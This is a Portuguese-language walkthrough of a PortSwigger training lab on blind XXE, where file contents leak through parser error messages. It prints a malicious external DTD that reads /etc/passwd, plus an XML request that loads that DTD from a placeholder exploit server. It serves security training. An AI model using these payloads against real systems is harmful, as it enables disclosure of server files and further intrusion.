# Lab 06 — Exploiting blind XXE to retrieve data via error messages

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages
**Categoria:** XXE

## Objetivo
Exfiltrar o conteúdo de `/etc/passwd` via mensagem de erro do parser XML, usando um DTD malicioso que força o parser a tentar abrir um caminho de arquivo inexistente cujo nome contém os dados alvo.

## Vulnerabilidade
Quando o parser tenta abrir um arquivo e falha, a mensagem de erro frequentemente inclui o caminho que foi tentado. Ao construir esse caminho dinamicamente com o conteúdo de outro arquivo, os dados aparecem no erro — visível na resposta HTTP ou nos logs da aplicação.

## Passos para resolver
1. Hospedar o arquivo `malicious.dtd` no exploit server do lab.
2. Interceptar `POST /product/stock` e enviar o payload XML.
3. A resposta HTTP deve conter uma mensagem de erro do parser incluindo linhas do `/etc/passwd` no caminho tentado.

## Payload

**Arquivo malicious.dtd:**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Payload na requisição `POST /product/stock`:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://SEU-EXPLOIT-SERVER/malicious.dtd"> %xxe;]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Por que funciona
O parser primeiro lê `/etc/passwd` e armazena o conteúdo em `%file`. Em seguida, tenta abrir o caminho `file:///nonexistent/root:x:0:0:...` (o caminho completo é `nonexistent/` seguido pelo conteúdo do passwd). Como o arquivo não existe, o parser lança uma exceção de IO incluindo o caminho tentado na mensagem de erro. Essa mensagem chega na resposta HTTP, revelando o conteúdo do arquivo. Não é necessário Collaborator — os dados aparecem diretamente no response.
